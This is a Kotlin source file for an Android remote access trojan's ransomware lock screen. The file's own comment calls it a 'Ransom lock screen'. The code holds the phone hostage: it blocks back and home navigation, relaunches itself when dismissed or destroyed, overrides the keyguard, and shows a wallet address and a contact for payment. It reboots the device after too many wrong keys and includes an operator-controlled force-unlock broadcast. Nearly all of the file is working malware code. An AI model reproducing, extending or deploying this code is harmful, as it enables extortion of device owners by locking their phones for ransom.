package com.godseye.rat

import android.app.Activity
import android.app.KeyguardManager
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.graphics.Color
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.view.Gravity
import android.view.ViewGroup
import android.view.WindowManager
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast

/**
 * Ransom lock screen.
 *
 * - Blocks back / home / recent (relauches itself on onUserLeaveHint).
 * - Shows wallet + contact baked into Config at build time.
 * - max_tries exceeded -> PowerManager.reboot().
 * - BootReceiver re-launches on BOOT_COMPLETED + USER_PRESENT.
 */
class LockActivity : Activity() {

    companion object {
        @Volatile var active = false
        @Volatile var tryCount = 0
    }

    private lateinit var etPin: EditText
    private lateinit var tvInfo: TextView
    private var unlockReceiver: BroadcastReceiver? = null

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        active = true
        lockDown()
        buildUi()
        registerForceUnlock()
    }

    private fun lockDown() {
        window.addFlags(
            WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON or
            WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED or
            WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON or
            WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O_MR1) {
            setShowWhenLocked(true)
            setTurnScreenOn(true)
            val km = getSystemService(Context.KEYGUARD_SERVICE) as KeyguardManager
            km.requestDismissKeyguard(this, null)
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            window.attributes.layoutInDisplayCutoutMode =
                WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES
        }
    }

    private fun buildUi() {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.parseColor("#0a0a0a"))
            gravity = Gravity.CENTER
            setPadding(dp(48), dp(48), dp(48), dp(48))
        }

        tvInfo = TextView(this).apply {
            text = lockText()
            setTextColor(Color.WHITE)
            textSize = 16f
            gravity = Gravity.CENTER
            setPadding(0, 0, 0, dp(48))
        }
        root.addView(tvInfo, LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT))

        etPin = EditText(this).apply {
            hint = "Enter unlock key"
            inputType = android.text.InputType.TYPE_CLASS_NUMBER or
                        android.text.InputType.TYPE_NUMBER_VARIATION_PASSWORD
            setTextColor(Color.WHITE)
            setHintTextColor(Color.GRAY)
            gravity = Gravity.CENTER
            textSize = 22f
            setPadding(dp(40), dp(20), dp(40), dp(20))
            setBackgroundColor(Color.parseColor("#1a1a1a"))
        }
        root.addView(etPin, LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
            bottomMargin = dp(32)
        })

        val btn = Button(this).apply {
            text = "UNLOCK"
            setTextColor(Color.WHITE)
            setBackgroundColor(Color.parseColor("#c62828"))
        }
        btn.setOnClickListener { checkPin() }
        root.addView(btn, LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT))

        setContentView(root)
    }

    private fun dp(v: Int) = (v * resources.displayMetrics.density).toInt()

    private fun lockText(): String {
        val left = (Config.maxTries - tryCount).coerceAtLeast(0)
        return buildString {
            append("DEVICE LOCKED\n\n")
            append("Enter unlock key to continue.\n\n")
            if (Config.wallet.isNotBlank())  append("Wallet: ${Config.wallet}\n\n")
            if (Config.contact.isNotBlank()) append("Contact: ${Config.contact}\n\n")
            append("Attempts remaining: $left")
        }
    }

    private fun checkPin() {
        val entered = etPin.text.toString().trim()
        if (entered.isNotBlank() && entered == Config.lockPin) {
            active = false
            tryCount = 0
            finish()
            return
        }
        tryCount++
        val left = Config.maxTries - tryCount
        if (left <= 0) {
            shutdown()
        } else {
            tvInfo.text = lockText()
            etPin.text.clear()
            Toast.makeText(this, "Wrong key. $left left.", Toast.LENGTH_SHORT).show()
        }
    }

    private fun shutdown() {
        try {
            val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
            pm.reboot(null)
        } catch (_: Throwable) {
            tvInfo.text = "DEVICE LOCKED\n\nToo many attempts.\nReboot to try again."
            etPin.isEnabled = false
        }
    }

    private fun registerForceUnlock() {
        unlockReceiver = object : BroadcastReceiver() {
            override fun onReceive(ctx: Context, intent: Intent) {
                active = false
                tryCount = 0
                finish()
            }
        }
        registerReceiver(unlockReceiver, IntentFilter("com.godseye.rat.FORCE_UNLOCK"))
    }

    override fun onBackPressed() {}

    override fun onUserLeaveHint() {
        Handler(Looper.getMainLooper()).postDelayed({
            if (Config.lockPin.isNotBlank()) {
                val i = Intent(this, LockActivity::class.java).apply {
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
                }
                startActivity(i)
            }
        }, 100)
    }

    override fun onDestroy() {
        unlockReceiver?.let { unregisterReceiver(it) }
        if (Config.lockPin.isNotBlank() && !active) {
            val i = Intent(this, LockActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            startActivity(i)
        }
        super.onDestroy()
    }
}